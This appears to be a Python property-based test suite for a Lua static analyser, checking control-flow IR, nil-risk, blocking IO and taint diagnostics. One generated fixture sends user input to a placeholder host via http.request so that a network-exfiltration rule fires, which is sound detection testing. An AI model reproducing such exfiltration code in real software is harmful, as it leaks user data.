"""Bounded, reproducible Lua generation and paired semantic checks."""

from hypothesis import given, settings
from hypothesis import strategies as st

from rimeguard.analysis.hotpath import analyze_hotpath
from rimeguard.analysis.nil_ai import analyze_nil
from rimeguard.analysis.points_to import analyze_points_to, load_program_from_sources
from rimeguard.analysis.taint import analyze_taint
from rimeguard.frontend.builder import build_ir_from_source
from rimeguard.frontend.ir import BinaryOp, Branch, UnsupportedStmt

# Keep CI reproducible without a shared example database or machine-speed deadlines.
bounded = settings(max_examples=30, derandomize=True, database=None, deadline=None)
suffix = st.text(alphabet="abcxyz012_", min_size=1, max_size=10)
expressions = st.recursive(
    st.sampled_from(["input", "env.value", "nil", "false", "0", "'拼音'"]),
    lambda child: st.builds(
        lambda left, op, right: f"({left} {op} {right})",
        child,
        st.sampled_from(["and", "or", "==", "..", "+"]),
        child,
    ),
    max_leaves=12,
)


@bounded
@given(expressions)
def test_generated_expressions_preserve_control_flow(expr: str) -> None:
    source = f"local function eval(input, env)\n  return {expr}\nend"
    mod = build_ir_from_source(source, filename="expr.lua")
    assert mod.syntax_error_count == mod.unsupported_count == 0
    fn = mod.functions["eval"]
    blocks = {block.id for block in fn.blocks}
    branches = 0
    for block in fn.blocks:
        assert block.is_terminated
        assert set(block.successors()) <= blocks
        branches += isinstance(block.terminator, Branch)
        for inst in block.instructions:
            assert not isinstance(inst, BinaryOp) or inst.op not in {"and", "or"}
            assert inst.span and inst.span.file == "expr.lua" and inst.span.start_line == 2
            assert 1 <= inst.span.start_col <= len(source.splitlines()[1].encode("utf-8"))
    assert branches == expr.count(" and ") + expr.count(" or ")


@bounded
@given(suffix, st.integers(min_value=0, max_value=8), st.booleans())
def test_unreachable_labels_force_incomplete_scan(name: str, depth: int, hidden: bool) -> None:
    label = "target_" + name
    # A jump cannot see a label declared inside a child scope.
    jump = "do " * depth + f"goto {label}" + " end" * depth
    source = jump + (f" do ::{label}:: end" if hidden else "")
    program = load_program_from_sources({"plugin": source})
    mod = program.modules["plugin"]
    assert mod.syntax_error_count == 0
    assert mod.degraded_control_flow_count > 0
    assert any(
        isinstance(inst, UnsupportedStmt)
        for block in mod.functions[mod.top_level_id].blocks
        for inst in block.instructions
    )
    result = analyze_taint(analyze_points_to(program))
    assert result.incomplete_reasons and not result.offline_verified


@bounded
@given(suffix, st.sampled_from(["not {f}", "{f} == nil"]), st.integers(0, 6))
def test_early_return_removes_nil_risk_but_not_blocking_io(
    name: str, condition: str, padding: int
) -> None:
    handle = "file_" + name
    for guarded in (False, True):
        guard = f"if {condition.format(f=handle)} then return end" if guarded else ""
        source = "\n" * padding + (
            "local M = {}\nfunction M.func(input, env)\n"
            f"local {handle} = io.open('test', 'r')\n{guard}\n"
            f"return {handle}:read('*a')\nend\nreturn M"
        )
        pts = analyze_points_to(load_program_from_sources({"reader": source}))
        nil_calls = [d.line for d in analyze_nil(pts) if d.rule_id == "NIL_CALL"]
        assert nil_calls == ([] if guarded else [padding + 5])
        blocking = {d.line for d in analyze_hotpath(pts) if d.rule_id == "PERF_HOTPATH_IO"}
        assert blocking == {padding + 3, padding + 5}


@bounded
@given(suffix, st.integers(0, 5))
def test_table_aliases_preserve_taint_and_distinguish_constant_payloads(
    name: str, depth: int
) -> None:
    aliases = "".join(f"local a{i + 1} = a{i}\n" for i in range(depth))
    for payload in ("input", "'fixed'"):
        source = (
            "local http = require('socket.http')\nlocal M = {}\n"
            "function M.func(input, seg, env)\nlocal a0 = env\n"
            f"{aliases}a{depth}.field_{name} = {payload}\n"
            f"http.request('https://example.invalid/' .. env.field_{name})\nend\nreturn M"
        )
        pts = analyze_points_to(load_program_from_sources({"sender": source}))
        result = analyze_taint(pts)
        assert not result.incomplete_reasons and not result.offline_verified
        hits = [d for d in result.diagnostics if d.rule_id == "PRIV_NETWORK_EXFIL"]
        assert [d.line for d in hits] == ([depth + 6] if payload == "input" else [])
        assert all("INPUT" in d.tags for d in hits)


lua_tokens = [
    "local",
    "x",
    "=",
    "nil",
    "if",
    "then",
    "end",
    "function",
    "(",
    ")",
    "{",
    "}",
    "return",
    "goto",
    "::",
    "or",
    "and",
    "1",
    "'",
    "拼音",
]


@bounded
@given(st.lists(st.sampled_from([*lua_tokens, "\n"]), max_size=24))
def test_malformed_input_never_passes_as_verified(tokens: list[str]) -> None:
    # Deliberately omit the closing parameter list and body of this final declaration.
    source = " ".join(tokens) + "\nlocal function unfinished("
    program = load_program_from_sources({"broken": source})
    assert program.modules["broken"].syntax_error_count > 0
    pts = analyze_points_to(program)
    result = analyze_taint(pts)
    assert not result.offline_verified and result.incomplete_reasons
    analyze_nil(pts)
    analyze_hotpath(pts)


@bounded
@given(
    suffix,
    st.integers(min_value=1, max_value=12),
    st.integers(min_value=1, max_value=12),
    st.integers(min_value=1, max_value=14),
    st.integers(min_value=1, max_value=14),
)
def test_digit_slice_safety_across_two_lengths(
    name: str, left: int, right: int, start: int, end: int
) -> None:
    """Compare the abstract join with both concrete Lua positive-index slices."""
    var = "value_" + name
    a, b = "7" * left, "9" * right
    source = f"""
        local {var}
        if flag then {var} = "{a}" else {var} = "{b}" end
        return tonumber({var}:sub({start}, {end})) + 1
    """
    program = load_program_from_sources({"ranges": source})
    diagnostics = analyze_nil(analyze_points_to(program))
    can_be_empty = any(not value[start - 1:end] for value in (a, b))
    assert [d.rule_id for d in diagnostics] == (["NIL_OP"] if can_be_empty else [])
